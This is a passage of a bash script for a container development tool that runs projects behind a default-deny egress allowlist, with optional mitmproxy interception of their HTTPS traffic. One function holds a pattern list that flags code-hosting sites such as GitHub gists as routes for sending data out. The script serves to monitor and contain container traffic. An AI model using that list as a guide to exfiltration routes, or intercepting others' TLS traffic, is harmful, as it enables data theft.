    # network it is the only way out, and the container's FIRST-RUN hook
    # (template setup: composer/npm/wp-cli) needs egress immediately. Starting
    # it afterwards left the hook unable to even resolve the proxy's name.
    # A capture CA that doesn't exist yet also needs mitmproxy started first.
    if ! container_running "$EGRESS_NAME" || ! container_running "$PROXY_NAME" || \
       { project_captures "$name" egress && [ ! -s "$EGRESS_DATA_DIR/mitmproxy/mitmproxy-ca-cert.pem" ]; }; then
      log "Starting the egress proxy first (restricted project needs it to reach the network)"
      ( PROXY_MKCERT_INSTALL="${PROXY_MKCERT_INSTALL:-0}"; cmd_proxy up ) \
        || warn "proxy failed to start — '$name' will have no network access"
    fi
  fi

  # Published ports: ssh (loopback) → in-container $SSHD_PORT, + <project>/ports.
  # Each ports line: "8080" → 127.0.0.1:8080:8080, or a full spec like
  # "3000:3000", "0.0.0.0:8080:80", "127.0.0.1:5173:5173".
  # Restricted projects publish NOTHING here (relayed via the proxy instead).
  local pub; pub=()
  if [ "$restricted" = 0 ]; then
    pub=(-p "127.0.0.1:$port:$SSHD_PORT")
    if [ -f "$pdir/ports" ]; then
      local _line _spec
      while IFS= read -r _line || [ -n "$_line" ]; do
        _spec="$(printf '%s' "${_line%%#*}" | tr -d '[:space:]')"
        [ -n "$_spec" ] || continue
        case "$_spec" in
          *:*) pub+=(-p "$_spec");;
          *)   pub+=(-p "127.0.0.1:$_spec:$_spec");;
        esac
      done < "$pdir/ports"
    fi
  fi

  # Custom /etc/hosts: give the container a writable /etc/hosts we own (a host
  # file created here), so the non-root entrypoint can rebuild it on every start
  # as base lines + hostname + two optional sources it merges in-container:
  #   * the project flake's declared entries (its profile's etc/hosts.extra) —
  #     read from the per-project profile already on NIXENV_EXTRA_PROFILE;
  #   * <project>/hosts.extra (host-side, local-only) — bind-mounted here if present.
  # With neither source it's just the base entries (equivalent to the default).
  local hostsmount
  touch "$pdir/etc-hosts"   # writable placeholder owned by us; entrypoint fills it
  hostsmount=(-v "$pdir/etc-hosts:/etc/hosts")
  [ -f "$pdir/hosts.extra" ] && hostsmount+=(-v "$pdir/hosts.extra:/etc/hosts.extra:ro")
  # The proxy's root CA (mkcert's or Caddy's internal), so the container can
  # trust https://*.$PROXY_DOMAIN. The entrypoint merges it into a CA bundle.
  [ -f "$PROXY_DIR/certs/rootCA.pem" ] && hostsmount+=(-v "$PROXY_DIR/certs/rootCA.pem:/etc/nixenv-proxy-ca.crt:ro")
  # 'capture' on: trust mitmproxy's CA, or every HTTPS request fails its check.
  # Trusting it is what lets the egress container read the traffic, so it is
  # mounted only for a project that has captured (capture_ca_trusted). Wait for
  # the CA only while capturing: with capture off mitmproxy isn't running and
  # would never write it.
  local capca="$EGRESS_DATA_DIR/mitmproxy/mitmproxy-ca-cert.pem"
  if [ "$restricted" = 1 ] && capture_ca_trusted "$name"; then
    if project_captures "$name" egress; then
      capture_wait_ca || warn "capture CA not ready yet — HTTPS from '$name' will fail until '$0 stop $name && $0 start $name'"
    fi
    [ -f "$capca" ] && hostsmount+=(-v "$capca:/etc/nixenv-capture-ca.crt:ro")
  fi

  local state="Started"
  if container_running "$cname"; then
    state="Already running:"
    log "Project '$name' already running as '$cname'"
    # A container created before key auth still runs the old, open sshd
    # — the fix only applies at creation. Say so, since nothing else would.
    if ! "$ENGINE" inspect -f '{{range .Mounts}}{{.Destination}} {{end}}' "$cname" 2>/dev/null \
         | grep -q '/etc/nixenv/authorized_keys'; then
      warn "'$name' was started before key-only ssh — it still accepts password-less logins"
      echo "    apply it with: $0 stop $name && $0 start $name"
    fi
    if ! "$ENGINE" inspect -f '{{range .Mounts}}{{.Destination}} {{end}}' "$cname" 2>/dev/null \
         | grep -q '/etc/nixenv/ssh_host_ed25519_key'; then
      warn "'$name' was started before host-key pinning — 'ssh $name' will report a changed host key"
      echo "    apply it with: $0 stop $name && $0 start $name"
    fi
    container_needs_recreate "$name" "$restricted" || true
  else
    container_exists "$cname" && "$ENGINE" rm -f "$cname" >/dev/null 2>&1 || true
    log "Starting service '$cname' ($RUNTIME_IMAGE) as uid $(id -u) — sshd on 127.0.0.1:$port, volumes $appv → $appmnt, $homev → /home/$APP_USER"
    # Extra engine parameters from <project>/extra-parameters, split into an
    # ARRAY so each flag becomes its own argv entry.
    # (if/fi, NOT `[ ] && cmd`: a false test would return 1 under set -e.)
    # Hardening, placed BEFORE extra_args so a deliberate override in
    # extra-parameters (e.g. --cap-add for podman-in-container) still wins.
    local harden; harden=($(container_hardening_args))
    # Memory/CPU limits from <project>/limits, also before extra_args.
    local limits limsum; limits=($(project_limit_args "$name")); limsum="$(project_limits_summary "$name" 2>/dev/null)"
    if [ -n "$limsum" ]; then log "limits ($pdir/limits): $limsum"; fi
    local _extra extra_args; _extra="$(project_extra_args "$name")"; extra_args=()
    if [ -n "$_extra" ]; then
      extra_args=($_extra)
      log "extra parameters ($pdir/extra-parameters): $_extra"
    fi
    "$ENGINE" run -d \
      --name "$cname" \
      --hostname "$name" \
      --network "$netarg" \
      --user "$(id -u):$(id -g)" \
      $(engine_userns) \
      ${harden[@]+"${harden[@]}"} \
      ${limits[@]+"${limits[@]}"} \
      --label "$LIMITS_LABEL=$limsum" \
      ${extra_args[@]+"${extra_args[@]}"} \
      --sysctl net.ipv4.ping_group_range="0 2147483647" \
      --sysctl net.ipv4.ip_unprivileged_port_start=0 \
      ${pub[@]+"${pub[@]}"} \
      ${egress_env[@]+"${egress_env[@]}"} \
      "${hostsmount[@]}" \
      -v "$NIX_VOLUME":/nix:ro \
      -v "$homev":/home/"$APP_USER" \
      -v "$appv":"$appmnt" \
      -v "$dbv":/databases \
      -v "$pdir/passwd":/etc/passwd:ro \
      -v "$pdir/group":/etc/group:ro \
      -v "$pdir/shadow":/etc/shadow:ro \
      -v "$pdir/ssh/authorized_keys":/etc/nixenv/authorized_keys:ro \
      -v "$pdir/ssh/host_ed25519_key":/etc/nixenv/ssh_host_ed25519_key:ro \
      -v "$pdir/.env.sh":/etc/nixenv/env.sh:ro \
      -v "$cprof/dot-claude":/home/"$APP_USER"/.claude \
      -v "$CLAUDE_DIR/projects/nixenv-$name":/home/"$APP_USER"/.claude/projects \
      -v "$CLAUDE_DIR/.credentials.json":/home/"$APP_USER"/.claude/.credentials.json \
      -v "$cprof/claude.json":/home/"$APP_USER"/.claude.json \
      -v "$ENTRYPOINT_FILE":/usr/local/bin/nixenv-entrypoint:ro \
      -w "$appmnt" \
      -e HOME=/home/"$APP_USER" \
      -e PROFILE="$PROFILE" \
      -e APP_USER="$APP_USER" \
      -e SSHD_PORT="$SSHD_PORT" \
      -e NIXENV_PROJECT="$name" \
      -e NIXENV_APP_MOUNT="$appmnt" \
      -e CLAUDE_CODE_PROJECT_DIR_NAME="nixenv-$name" \
      -e NIXENV_PROXY_NAME="$PROXY_NAME" \
      -e NIXENV_CONTAINER_PREFIX="$CONTAINER_PREFIX" \
      -e NIXENV_PROXY_DOMAIN="$PROXY_DOMAIN" \
      -e NIXENV_EXTRA_PROFILE="$(project_profile "$name")" \
      "$(img "$RUNTIME_IMAGE")" \
      sh /usr/local/bin/nixenv-entrypoint >/dev/null
    log "Started '$cname'"
  fi
  if [ "$restricted" = 1 ]; then
    # Refresh so the proxy picks up this project's ACL + ssh/port relays (the
    # relays need the container to exist, hence after the start above).
    log "Refreshing proxy (egress allowlist + ssh relay for '$name')"
    ( DASHBOARD_REFRESH=0; proxy_refresh_for_run ) \
      || warn "proxy refresh failed — '$0 proxy up' manually (ssh relies on its relay)"
  else
    DASHBOARD_REFRESH=0 ensure_proxy_running   # bring the shared proxy up on first project start
  fi
  dashboard_refresh
  dashboard_refresh_later   # again once its services had time to listen
  if [ "$verbose" = 0 ]; then
    run_summary "$name" "$state" "$restricted"
    return 0
  fi
  echo "   ssh:    $0 ssh $name   (or: ssh -p $port -i $pdir/ssh/id_ed25519 $APP_USER@127.0.0.1)"
  echo "   shell:  $0 shell $name   ($ENGINE exec, no key needed)"
  if [ "$restricted" = 1 ]; then
    echo "   egress: RESTRICTED — allowed: $(tr '\n' ' ' < "$pdir/allowed_hosts" 2>/dev/null || echo '(none)')"
    echo "           add hosts: $0 allow $name <domain>…   watch: $0 egress $name"
  fi
  if [ "$restricted" = 1 ] && [ -f "$pdir/capture" ]; then
    echo "   capture: ON ($(capture_directions "$name")) — $0 capture $name web | log -f | tui"
  fi
  if [ "$PROXY_AUTOSTART" = 1 ] && container_running "$PROXY_NAME"; then
    echo "   proxy:  https://$name-<port>.$PROXY_DOMAIN/   (via '$PROXY_NAME')"
  fi
  if [ -f "$pdir/ports" ] && grep -q '[^[:space:]]' "$pdir/ports" 2>/dev/null; then
    echo "   ports:  $(grep -v '^[[:space:]]*#' "$pdir/ports" | tr -s '[:space:]' ' ')"
  fi
  if [ -f "$pdir/hosts.extra" ] && grep -q '[^[:space:]]' "$pdir/hosts.extra" 2>/dev/null; then
    echo "   hosts:  merged /etc/hosts.extra ($(grep -vc '^[[:space:]]*#' "$pdir/hosts.extra") entries)"
  fi
  echo "   stop:   $0 stop $name"
  if container_running "$PROXY_NAME" && ! proxy_serves_dashboard; then
    # 'run' leaves a running proxy alone (recreating it cuts relayed sessions),
    # so one from before the dashboard keeps serving a blank page: say so.
    echo "   ports:  $0 ps   ($(dashboard_page_url) needs a proxy restart: $0 proxy up)"
  else
    echo "   ports:  $0 ps   (or $(dashboard_project_url "$name"))"
  fi
}

# The short output of 'start' (no -v): one status line, how to get in, where it
# is served, and the egress state. 'start -v' prints the full details.
run_summary() {
  local name="$1" state="$2" restricted="$3" pdir n
  pdir="$(project_dir "$name")"
  NIXENV_QUIET=0 ok "$state '$(container_name "$name")'"
  echo "   ssh:    $0 ssh $name   shell: $0 shell $name"
  if [ "$PROXY_AUTOSTART" = 1 ] && container_running "$PROXY_NAME"; then
    echo "   web:    https://$name-<port>.$PROXY_DOMAIN/"
    echo "   status: $(dashboard_project_url "$name")"
  fi
  if [ "$restricted" = 1 ]; then
    n="$(grep -c '[^[:space:]]' "$pdir/allowed_hosts" 2>/dev/null || true)"
    echo "   egress: restricted, ${n:-0} host(s) allowed   watch: $0 egress $name"
    if [ -f "$pdir/capture" ]; then
      echo "   capture: ON ($(capture_directions "$name")) — $0 capture $name web"
    fi
  fi
  if container_running "$PROXY_NAME" && ! proxy_serves_dashboard; then
    warn "$(dashboard_page_url) needs a proxy restart: $0 proxy up"
  fi
  echo "   details: $0 start $name -v"
}

# =============================================================================
# expose — publish extra port(s) for a project (stored in <project>/ports),
#          then restart it to apply. Examples of a <spec>:
#   8080            → 127.0.0.1:8080:8080  (loopback, host==container)
#   3000:3000       → host:container on 127.0.0.1
#   0.0.0.0:80:80   → bind all interfaces (reachable from your network)
# =============================================================================
cmd_expose() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 expose <project> <port|host:container>..."
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  shift
  [ "$#" -gt 0 ] || die "give at least one port to expose"
  local pdir; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name' — run '$0 init $name' first"

  local pf="$pdir/ports" p
  touch "$pf"
  for p in "$@"; do
    p="$(printf '%s' "$p" | tr -d '[:space:]')"
    [ -n "$p" ] || continue
    if grep -qxF "$p" "$pf" 2>/dev/null; then
      warn "already listed: $p"
    else
      printf '%s\n' "$p" >> "$pf"; ok "added port $p"
    fi
  done

  if resolve_engine 2>/dev/null && container_running "$(container_name "$name")"; then
    warn "restarting '$name' to apply the new ports"
    cmd_stop "$name" >/dev/null 2>&1 || true
    cmd_run "$name"
  else
    log "ports saved — they apply on the next '$0 start $name'"
  fi
}

# =============================================================================
# limits — memory and CPU limits for a project's container (stored in
#          <project>/limits), then restart it to apply. Examples:
#   limits shop                       show the current limits
#   limits shop memory=4g cpus=2      set both (512m, 4g; 2, 1.5)
#   limits shop memory=               remove one limit
#   limits shop off                   remove every limit
# =============================================================================
cmd_limits() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 limits <project> [memory=<size>] [cpus=<n>] | off"
  valid_project_name "$name" || die "invalid project name: $name"
  shift
  local pdir; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name' — run '$0 init $name' first"
  local lf="$pdir/limits"
  [ -L "$lf" ] && die "$lf is a symlink — refusing to use it (replace it with a regular file)"

  if [ "$#" -eq 0 ]; then
    local cur; cur="$(project_limits_summary "$name")"
    echo "limits for '$name': ${cur:-none (no memory or CPU limit)}"
    echo "  set with: $0 limits $name memory=4g cpus=2   (remove: $0 limits $name off)"
    return 0
  fi

  local k a mem cpus
  mem="$(project_limit "$name" memory)"; cpus="$(project_limit "$name" cpus)"
  for a in "$@"; do
    case "$a" in
      off|none|clear) mem=""; cpus="";;
      --*=*|*=*)
        a="${a#--}"; k="${a%%=*}"; a="${a#*=}"
        case "$k" in mem) k=memory;; cpu) k=cpus;; esac
        if [ -n "$a" ] && ! valid_limit "$k" "$a"; then
          case "$k" in
            memory) die "invalid memory '$a' — a number with an optional b/k/m/g unit, e.g. 512m or 4g";;
            cpus)   die "invalid cpus '$a' — a number above 0, e.g. 2 or 1.5";;
            *)      die "unknown limit '$k' — use memory=<size> or cpus=<n>";;
          esac
        fi
        case "$k" in memory) mem="$a";; cpus) cpus="$a";; esac;;
      *) die "invalid argument '$a' — use memory=<size>, cpus=<n> or off";;
    esac
  done

  if [ -z "$mem$cpus" ]; then
    rm -f "$lf"; ok "no memory or CPU limit for '$name'"
  else
    {
      echo "# nixenv: memory and CPU limits for this container (written by 'limits')."
      if [ -n "$mem" ]; then echo "memory=$mem"; fi
      if [ -n "$cpus" ]; then echo "cpus=$cpus"; fi
    } > "$lf"
    ok "limits for '$name': $(project_limits_summary "$name")"
  fi

  if resolve_engine 2>/dev/null && container_running "$(container_name "$name")"; then
    warn "restarting '$name' to apply the new limits"
    cmd_stop "$name" >/dev/null 2>&1 || true
    cmd_run "$name"
  else
    log "limits saved — they apply on the next '$0 start $name'"
  fi
}

# =============================================================================
# host — convenience: append /etc/hosts entries to <project>/hosts.extra (native
#        /etc/hosts format), then restart to apply. You can equally edit the file
#        by hand — the entrypoint merges it into /etc/hosts on every start.
#        Each <entry> is "name:ip" (converted to "ip<TAB>name"). Examples:
#   db:10.0.0.5        →  10.0.0.5   db
#   api.local:127.0.0.1
# =============================================================================
cmd_host() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 host <project> <name:ip>..."
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  shift
  [ "$#" -gt 0 ] || die "give at least one 'name:ip' entry"
  local pdir; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name' — run '$0 init $name' first"

  local hf="$pdir/hosts.extra" h nm ip line
  touch "$hf"
  for h in "$@"; do
    h="$(printf '%s' "$h" | tr -d '[:space:]')"
    [ -n "$h" ] || continue
    case "$h" in *:*) ;; *) die "invalid entry '$h' — expected name:ip";; esac
    nm="${h%%:*}"; ip="${h#*:}"   # ip = everything after the FIRST ':' (IPv6-safe)
    [ -n "$nm" ] && [ -n "$ip" ] || die "invalid entry '$h' — expected name:ip"
    # The ip part must be a literal address: IPv4 (digits/dots) or IPv6 (has ':').
    # Names like 'host-gateway' are --add-host magic, invalid in a hosts file.
    # To reach a public <project>-<port>.$PROXY_DOMAIN URL from inside the
    # container, use 127.0.0.1 — the loopback relay forwards it to the proxy.
    case "$ip" in
      *:*) ;;                                  # IPv6
      *[!0-9.]*) die "'$ip' is not an IP address (hosts.extra needs literal IPs)";;
    esac
    line="$(printf '%s\t%s' "$ip" "$nm")"
    if grep -qxF "$line" "$hf" 2>/dev/null; then
      warn "already listed: $line"
    else
      printf '%s\n' "$line" >> "$hf"; ok "added host: $ip $nm"
    fi
  done

  if resolve_engine 2>/dev/null && container_running "$(container_name "$name")"; then
    warn "restarting '$name' to apply the new hosts"
    cmd_stop "$name" >/dev/null 2>&1 || true
    cmd_run "$name"
  else
    log "hosts saved — they apply on the next '$0 start $name'"
  fi
}

# =============================================================================
# restrict — toggle egress restriction for a project. ON is the DEFAULT for
#            every project; 'off' opts out (writes the <project>/unrestricted
#            marker), 'on' re-enables.
#   usage: restrict <project> [on|off]     (default: on)
# =============================================================================
cmd_restrict() {
  local name="${1:-}" mode="${2:-on}"
  [ -n "$name" ] || die "usage: $0 restrict <project> [on|off]"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  local pdir; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name' — run '$0 init $name' first"

  case "$mode" in
    on)
      rm -f "$pdir/unrestricted"; touch "$pdir/allowed_hosts"
      ok "egress restriction ON for '$name' (default-deny — this is the default)"
      log "validated hosts file: $pdir/allowed_hosts  (add with: $0 allow $name <domain>…)"
      ;;
    off)
      touch "$pdir/unrestricted"
      warn "egress restriction OFF for '$name' — full internet access (allowed_hosts kept)"
      ;;
    *) die "usage: $0 restrict <project> [on|off]";;
  esac

  # Apply now if the project is running: recreate it on the right network, which
  # also refreshes the proxy (ACLs, relays).
  if resolve_engine 2>/dev/null && container_running "$(container_name "$name")"; then
    warn "restarting '$name' to apply"
    cmd_stop "$name" >/dev/null 2>&1 || true
    cmd_run "$name"
  else
    log "applies on the next '$0 start $name'"
  fi
}

# =============================================================================
# allow — add validated egress host(s) to a project's allowlist and reload.
#   usage: allow <project> <domain|ip>...
# =============================================================================
cmd_allow() {
  local name="${1:-}"
  [ -n "$name" ] || die "usage: $0 allow <project> <domain|ip>..."
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  shift
  [ "$#" -gt 0 ] || die "give at least one domain (e.g. registry.npmjs.org)"
  local pdir d; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name' — run '$0 init $name' first"

  local nd
  for d in "$@"; do
    [ -n "$(printf '%s' "$d" | tr -d '[:space:]')" ] || continue
    nd="$(normalize_allowed_host "$d")" \
      || die "invalid host '$d' (domain, .domain for subdomains, or IP — no schemes/ports/paths)"
    add_allowed_host "$name" "$nd"
  done

  if ! is_restricted "$name"; then
    log "saved — note '$name' is NOT restricted (it opted out; enable: $0 restrict $name on)"
    return 0
  fi
  # HOT-reload squid's ACLs — no egress/proxy recreate, so relayed ssh/zmx
  # sessions, open tunnels and ingress stay up. (write_egress_configs overwrites the bind-mounted config in
  # place; 'squid -k reconfigure' re-reads it.) Falls back to a full 'proxy up'
  # if squid isn't running in the proxy yet (e.g. proxy predates restriction).
  if resolve_engine 2>/dev/null && container_running "$EGRESS_NAME"; then
    write_egress_configs
    if "$ENGINE" exec "$EGRESS_NAME" "$PROFILE/bin/squid" -f /etc/egress/squid.conf -k reconfigure >/dev/null 2>&1; then
      ok "allowlist reloaded (hot — no proxy restart)"
    else
      warn "hot reload failed — recreating the proxy"
      ( PROXY_MKCERT_INSTALL="${PROXY_MKCERT_INSTALL:-0}"; cmd_proxy up )
    fi
  else
    log "applies when the proxy starts ('$0 proxy up' or next '$0 start $name')"
  fi
}

# =============================================================================
# egress — show a restricted project's egress log (squid): which domains were
#          requested, what was allowed (TCP_TUNNEL) vs denied (TCP_DENIED).
#   usage: egress <project> [-f]
# =============================================================================
# Point out allowlist entries that are wider than they look. An allowed
# host is a place data can be SENT, not just fetched from.
egress_allowlist_notes() {
  local pdir f d wild="" forges=""
  pdir="$(project_dir "$1")"; f="$pdir/allowed_hosts"
  [ -f "$f" ] || return 0
  while IFS= read -r d || [ -n "$d" ]; do
    d="$(printf '%s' "${d%%#*}" | tr -d '[:space:]')"
    [ -n "$d" ] || continue
    case "$d" in .*) wild="$wild $d";; esac
    case "$d" in
      github.com|.github.com|gist.github.com|*githubusercontent.com|gitlab.com|.gitlab.com|bitbucket.org|codeberg.org|gitlab.*|git.*)
        forges="$forges $d";;
    esac
  done < "$f"
  if [ -n "$wild$forges" ] || [ ! -f "$pdir/ssh_hosts" ]; then
    echo "── allowlist notes ─────────────────────────────────"
  fi
  if [ -n "$wild" ]; then
    echo "   wildcards:$wild"
    echo "     → every subdomain is allowed, including ones other people control"
  fi
  if [ -n "$forges" ]; then
    echo "   forges:$forges"
    echo "     → code can push to ANY repo/gist there, not just yours (an exit for data)"
  fi
  if [ ! -f "$pdir/ssh_hosts" ]; then
    echo "   port 22 is open to every allowed host — list your git hosts in"
    echo "     $pdir/ssh_hosts to limit it (then '$0 proxy reload')"
  fi
  return 0
}

cmd_egress() {
  local name="${1:-}" follow="${2:-}"
  [ -n "$name" ] || die "usage: $0 egress <project> [-f]"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  # squid moved to its own container; an older proxy logged into the proxy dir.
  local logf="$EGRESS_DATA_DIR/egress.log"
  [ -f "$logf" ] || [ ! -f "$PROXY_DIR/data/egress.log" ] || logf="$PROXY_DIR/data/egress.log"
  [ -f "$logf" ] || die "no egress log at $logf — is the proxy running with a restricted project?"

  # Squid access log: time elapsed client action/status bytes method host:port …
  # Filter to this project via its internal-net subnet prefix when we can.
  local prefix=""
  if resolve_engine 2>/dev/null; then
    prefix="$(net_subnet "$(internal_net "$name")" 2>/dev/null | cut -d/ -f1 | sed 's/\.0*$//')"
  fi

  if [ "$follow" = "-f" ]; then
    log "following $logf (Ctrl-C to stop)"
    if [ -n "$prefix" ]; then exec tail -f "$logf" | grep --line-buffered "$prefix"
    else exec tail -f "$logf"; fi
  fi

  log "Egress for '$name' (log: $logf)"
  egress_allowlist_notes "$name"
  local lines
  if [ -n "$prefix" ]; then lines="$(grep "$prefix" "$logf" 2>/dev/null || true)"
  else lines="$(cat "$logf" 2>/dev/null || true)"; warn "could not resolve '$name' subnet — showing ALL projects"; fi
  [ -n "$lines" ] || { warn "no egress traffic logged yet"; return 0; }

  # URI field ($7) is "host:port" for CONNECT but a full "http://host/path" for
  # plain-HTTP requests — strip scheme/path/port down to the bare domain.
  _dom='s#^[a-z]*://##; s#/.*$##; s#:[0-9]*$##'
  echo "── allowed (validated) ─────────────────────────────"
  printf '%s\n' "$lines" | awk '$4 !~ /DENIED/ {print $7}' | sed "$_dom" | sort | uniq -c | sort -rn | head -20
  echo "── DENIED (add with: $0 allow $name <domain>) ──"
  printf '%s\n' "$lines" | awk '$4 ~ /DENIED/ {print $7}' | sed "$_dom" | sort | uniq -c | sort -rn | head -20
  echo "── last 10 raw entries ─────────────────────────────"
  printf '%s\n' "$lines" | tail -10
}

# =============================================================================
# capture — record a restricted project's HTTP(S) traffic with mitmproxy.
#   usage: capture <project> [on [egress|ingress]|off|untrust|status|web|log [-f]|tui|har <file>|clear]
# =============================================================================
# mitmproxy runs in the egress container BEHIND squid: squid still decides what
# a project may reach (and refuses the rest without resolving it); only allowed
# requests reach the project's own mitmproxy listener. 'egress' = the project's
# outbound requests (HTTPS is decrypted: the container trusts mitmproxy's CA
# while capture is on); 'ingress' = requests to its public URLs, routed by Caddy
# through mitmproxy on the way in. Files: $EGRESS_DATA_DIR/captures/<p>.{flows,log}.
cmd_capture() {
  local name="${1:-}" sub="${2:-status}"
  [ -n "$name" ] || die "usage: $0 capture <project> [on [egress|ingress]|off|untrust|status|web|log [-f]|tui|har <file>|clear]"
  case "$name" in */*|.|..) die "invalid project name: $name";; esac
  local pdir; pdir="$(project_dir "$name")"
  [ -d "$pdir" ] || die "unknown project '$name' — run '$0 init $name' first"
  local cdir="$EGRESS_DATA_DIR/captures"
  local flows="$cdir/$name.flows" logf="$cdir/$name.log"

  case "$sub" in
    on)
      # Only a restricted project has squid (and so mitmproxy) in its path; an
      # unrestricted one talks to the internet directly.
      is_restricted "$name" || die "'$name' is unrestricted — its traffic does not go through the egress proxy. Enable with: $0 restrict $name on"
      local dirs="${3:-}"
      case "$dirs" in
        ""|both) dirs="egress
ingress";;
        egress|ingress) ;;
        *) die "usage: $0 capture $name on [egress|ingress]   (default: both)";;
      esac
      require_engine
      volume_exists && "$ENGINE" run --rm -v "$NIX_VOLUME":/nix:ro "$(img "$RUNTIME_IMAGE")" \
          test -x "$PROFILE/bin/mitmweb" >/dev/null 2>&1 \
        || die "mitmproxy is not in the shared store yet — run '$0 build' (or '$0 update') first"
      printf '%s\n' "$dirs" > "$pdir/capture"
      # Keep trusting the CA after 'off', so the NEXT capture needs no restart.
      project_captures "$name" egress && : > "$pdir/capture-trust"
      warn "Captures record EVERYTHING that crosses the wire — tokens, cookies, git"
      warn "credentials included. They stay on this machine (owner-only): $cdir"
      capture_apply "$name"
      ok "capture ON for '$name' ($(capture_directions "$name"))"
      if project_captures "$name" egress && container_running "$(container_name "$name")" \
         && ! container_needs_recreate "$name" 1 >/dev/null 2>&1; then
        warn "'$name' must restart to trust the capture CA — until then its HTTPS requests FAIL"
        log  "(one time only: it keeps trusting the CA from now on — '$0 capture $name untrust' revokes)"
        if confirm_tty "Restart '$name' now?"; then
          cmd_stop "$name" && cmd_run "$name"
        else
          echo "    apply it with: $0 stop $name && $0 start $name"
        fi
      fi
      echo "   UI:   $0 capture $name web      live log: $0 capture $name log -f"
      ;;
    off)
      [ -f "$pdir/capture" ] || { log "capture is already off for '$name'"; return 0; }
      rm -f "$pdir/capture"
      capture_apply "$name"
      ok "capture OFF for '$name' (recorded files kept — '$0 capture $name clear' deletes them)"
      if capture_ca_trusted "$name"; then
        log "'$name' keeps trusting the capture CA, so the next 'capture on' needs no restart"
        log "    revoke: $0 capture $name untrust"
      fi
      ;;
    untrust)
      project_captures "$name" egress && die "egress capture is on for '$name' — '$0 capture $name off' first"
      [ -f "$pdir/capture-trust" ] || { log "'$name' does not keep the capture CA"; return 0; }
      rm -f "$pdir/capture-trust"
      ok "'$name' no longer trusts the capture CA after its next restart"
      if container_running "$(container_name "$name")" 2>/dev/null; then
        echo "    apply it with: $0 stop $name && $0 start $name"
      fi
      ;;
    status)
      if [ -f "$pdir/capture" ]; then ok "capture ON for '$name' ($(capture_directions "$name"))"
      else log "capture OFF for '$name'"; fi
      [ -f "$pdir/capture-trust" ] && echo "   trusts the capture CA (kept after the first capture; '$0 capture $name untrust' revokes)"
      [ -f "$flows" ] && echo "   flows: $flows ($(wc -c < "$flows" | tr -d ' ') bytes)"
      [ -f "$logf" ]  && echo "   log:   $logf ($(wc -l < "$logf" | tr -d ' ') requests)"
      return 0
      ;;
    web)
      [ -f "$pdir/capture" ] || die "capture is off for '$name' — turn it on first: $0 capture $name on"
      local tok; tok="$(cat "$EGRESS_DATA_DIR/mitmweb.token" 2>/dev/null || true)"
      [ -n "$tok" ] || die "no capture UI yet — '$0 proxy up' starts it"
      require_engine
      container_running "$EGRESS_NAME" || warn "the egress proxy is not running — '$0 proxy up'"
      container_running "$PROXY_NAME" || warn "the proxy is not running — '$0 proxy up'"
      # One mitmweb serves every captured project; the fragment pre-filters it
      # to this one (flows are tagged '<project> <direction>').
      log "mitmweb UI (pre-filtered to '$name'; clear the filter to see every captured project):"
      echo "    $(capture_ui_url "$name")/?token=$tok#/flows?s=~comment%20$name"
      echo "    (the token is the UI password — treat the URL as a secret)"
      ;;
    log)
      [ -f "$logf" ] || die "nothing captured for '$name' yet ($logf)"
      if [ "${3:-}" = "-f" ]; then exec tail -f "$logf"; fi
      tail -n 50 "$logf"
      ;;
    tui)
      [ -f "$flows" ] || die "nothing captured for '$name' yet ($flows)"
      require_engine
      container_running "$EGRESS_NAME" || die "the egress proxy is not running — '$0 proxy up'"
      # Read-only: -n (no proxy listener) over the recorded file.
      exec "$ENGINE" exec -it -e TERM="${TERM:-xterm-256color}" -e HOME=/data "$EGRESS_NAME" \
        "$PROFILE/bin/mitmproxy" -n -r "/data/captures/$name.flows" --set confdir=/data/mitmproxy
      ;;
    har)
      local out="${3:-}"
      [ -n "$out" ] || die "usage: $0 capture $name har <file.har>"
      [ -f "$flows" ] || die "nothing captured for '$name' yet ($flows)"
      require_engine
      container_running "$EGRESS_NAME" || die "the egress proxy is not running — '$0 proxy up'"
      "$ENGINE" exec -e HOME=/data "$EGRESS_NAME" "$PROFILE/bin/mitmdump" -q -n \
          -r "/data/captures/$name.flows" --set confdir=/data/mitmproxy \
          --set hardump="/data/captures/$name.har" \
        || die "mitmdump could not export $flows"
      ( umask 077; cat "$cdir/$name.har" > "$out" ) && rm -f "$cdir/$name.har"
      ok "wrote $out (contains whatever was captured — treat it as a secret)"
      ;;
    clear)
      rm -f "$flows" "$logf"
      # mitmproxy holds the files open — and every project's flows in the UI.
      if resolve_engine 2>/dev/null && container_running "$EGRESS_NAME"; then capture_restart; fi
      ok "deleted the captures of '$name' (the UI restarted: its view of every project is cleared)"
      ;;
    *) die "usage: $0 capture <project> [on [egress|ingress]|off|untrust|status|web|log [-f]|tui|har <file>|clear]";;
  esac
}

# Regenerate squid/mitmproxy/Caddy config after <project>/capture changed and
# apply it live: squid reloads, mitmproxy restarts with the new listeners, and
# Caddy reloads its ingress routes. Nothing is recreated unless the capture UI
# port must appear or disappear. Without a running proxy it applies at next run.
capture_apply() {
  resolve_engine 2>/dev/null || { log "applies at the next '$0 start $1'"; return 0; }
  if ! container_running "$PROXY_NAME"; then
    log "applies when the proxy starts ('$0 proxy up' or next '$0 start $1')"
    return 0
  fi
  ( PROXY_MKCERT_INSTALL="${PROXY_MKCERT_INSTALL:-0}"; cmd_proxy reload ) \
    || warn "proxy reload failed — '$0 proxy up' applies it"
  if project_captures "$1" egress; then
    capture_wait_ca || warn "mitmproxy has not written its CA yet — see '$0 proxy logs egress'"
  fi
}

# =============================================================================
# proxy — a shared Caddy reverse proxy for all projects. Routes
#   https://<project>-<port>.<PROXY_DOMAIN>/  →  nixenv-<project>:<port>
# over the shared user network. TLS uses a trusted wildcard cert when `mkcert`
# is installed, else Caddy's internal CA. Caddy binds 8080/8443 in-container
# (non-root); the host publish maps PROXY_HTTP_PORT/PROXY_HTTPS_PORT onto them.
# =============================================================================

